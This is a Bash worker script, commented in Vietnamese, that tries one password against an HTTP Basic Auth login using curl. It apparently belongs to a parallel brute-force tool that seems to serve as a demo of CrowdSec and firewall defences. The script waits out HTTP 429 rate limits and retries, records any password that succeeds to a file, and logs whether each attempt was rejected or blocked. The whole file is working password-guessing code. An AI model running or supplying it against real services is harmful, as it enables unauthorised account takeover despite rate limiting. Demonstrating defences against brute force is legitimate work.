#!/usr/bin/env bash
# Thử 1 mật khẩu HTTP Basic Auth (được http-bruteforce.sh gọi song song). Tham số: <số thứ tự> <mật khẩu>
# Gặp 429 (bị giới hạn tốc độ) thì chờ 1 giây rồi thử lại, như công cụ brute force thật.
n=$1; pw=$2; waits=0; EN=${EN:-0}
[ -e "$FOUND" ] && exit 0
while :; do
  code=$(curl -s -o /dev/null -m 4 -w '%{http_code}' -u "${LOGIN}:${pw}" "http://${TARGET}${URLPATH}")
  [ "$code" = 429 ] && [ $waits -lt 20 ] || break
  waits=$((waits+1)); sleep 1
done
if [ "$EN" = 1 ]; then
  note=""; [ $waits -gt 0 ] && note=" (waited ${waits}s due to HTTP 429)"
  case "$code" in
    200) echo "$pw" > "$FOUND"; echo "[+] $(date +%T) #$n '$pw' -> HTTP 200 LOGIN SUCCESS$note" ;;
    401) echo "[-] $(date +%T) #$n '$pw' -> HTTP 401 wrong$note" ;;
    403) echo "[x] $(date +%T) #$n '$pw' -> HTTP 403 blocked by CrowdSec$note" ;;
    000) echo "[x] $(date +%T) #$n '$pw' -> no connection (blocked at the firewall)$note" ;;
    *)   echo "[?] $(date +%T) #$n '$pw' -> HTTP $code$note" ;;
  esac
else
  note=""; [ $waits -gt 0 ] && note=" (phải chờ ${waits}s vì HTTP 429)"
  case "$code" in
    200) echo "$pw" > "$FOUND"; echo "[+] $(date +%T) #$n '$pw' -> HTTP 200 ĐĂNG NHẬP THÀNH CÔNG$note" ;;
    401) echo "[-] $(date +%T) #$n '$pw' -> HTTP 401 sai$note" ;;
    403) echo "[x] $(date +%T) #$n '$pw' -> HTTP 403 bị CrowdSec chặn$note" ;;
    000) echo "[x] $(date +%T) #$n '$pw' -> không kết nối được (bị chặn ở tường lửa)$note" ;;
    *)   echo "[?] $(date +%T) #$n '$pw' -> HTTP $code$note" ;;
  esac
fi
exit 0
